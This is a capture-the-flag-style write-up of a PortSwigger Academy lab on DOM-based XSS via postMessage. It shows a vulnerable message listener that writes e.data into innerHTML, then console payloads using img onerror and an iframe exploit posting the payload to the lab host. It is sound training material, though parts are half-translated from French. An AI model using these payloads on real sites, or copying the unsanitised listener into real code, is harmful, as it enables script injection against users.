---
title: "XSS DOM via Web Messages | PortSwigger"
description: >-
  XSS DOM via Web Messages notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: code-branch
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# XSS DOM via Web Messages

### DOM XSS Using Web Messages

{% embed URL="https://portswigger.net/web-security/dom-based/controlling-the-web-message-source/lab-dom-XSS-using-web-messages" %}

Exploit an XSS-based DOM vulnerability based on web messages (`postMessage`) to cause the `print()` function to be called on the target page by sending a load via the operating server.

#### Observed Behaviour (source Code)

The page listens to posted messages and directly injects received content into `#ads` element without disinfection:

<pre class="language-HTML"><code class="lang-HTML"><strong>&#x3C;script>
</strong>   window.addEventListener('message', function(e) {
   document.getElementById('ads').innerHTML = e.data;
   })
&#x3C;/script>
</code></pre>

This means that any `e.data` received will be rendered as HTML in `#ads`, opening the door to an XSS DOM if an attacker can post a controlled message.

<figure><img src="../../.gitbook/assets/image (3070).png" alt=""><figcaption></figcaption></figure>

#### Tests Interactifs (console)

Examples of messages sent from the parent's console / d

* message texte simple

```javascript
window.parent.postMessage('This is a test');
```

<figure><img src="../../.gitbook/assets/image (3071).png" alt=""><figcaption></figcaption></figure>

* injection HTML

```javascript
window.parent.postMessage('<h1>hello</h1>');
```

<figure><img src="../../.gitbook/assets/image (3072).png" alt="" width="490"><figcaption></figcaption></figure>

* alert test (XSS)

```jsx
window.parent.postMessage("<img src='0' onerror=alert(0)>");
```

<figure><img src="../../.gitbook/assets/image (3073).png" alt=""><figcaption></figcaption></figure>

* cause `print()` ( lab lens)

```javascript
window.parent.postMessage("<img src='0' onerror=print()>");
```

<figure><img src="../../.gitbook/assets/image (3074).png" alt=""><figcaption></figcaption></figure>

#### Iframe Exploit on the Exploit Server

Example of the HTML hosted on your server that loads the target page into an iframe and then posts the payload to the load of the iframe:

```mathml
<iframe
  width="600"
  height="600"
  src="https://0a2300d804f6c0f7810084f10093007d.web-security-academy.net/"
  onload="this.contentWindow.postMessage('This is a test', '*');">
</iframe>
```

<figure><img src="../../.gitbook/assets/image (3075).png" alt=""><figcaption></figcaption></figure>

To trigger `print()` on the target page, send the payload containing `img` element with `onerror=print()`:

```html
<iframe
  width="600"
  height="600"
  src="https://0a2300d804f6c0f7810084f10093007d.web-security-academy.net/"
  onload="this.contentWindow.postMessage('<img src=0 onerror=print()>', '*');">
</iframe>
```

<figure><img src="../../.gitbook/assets/image (3076).png" alt="" width="563"><figcaption></figcaption></figure>
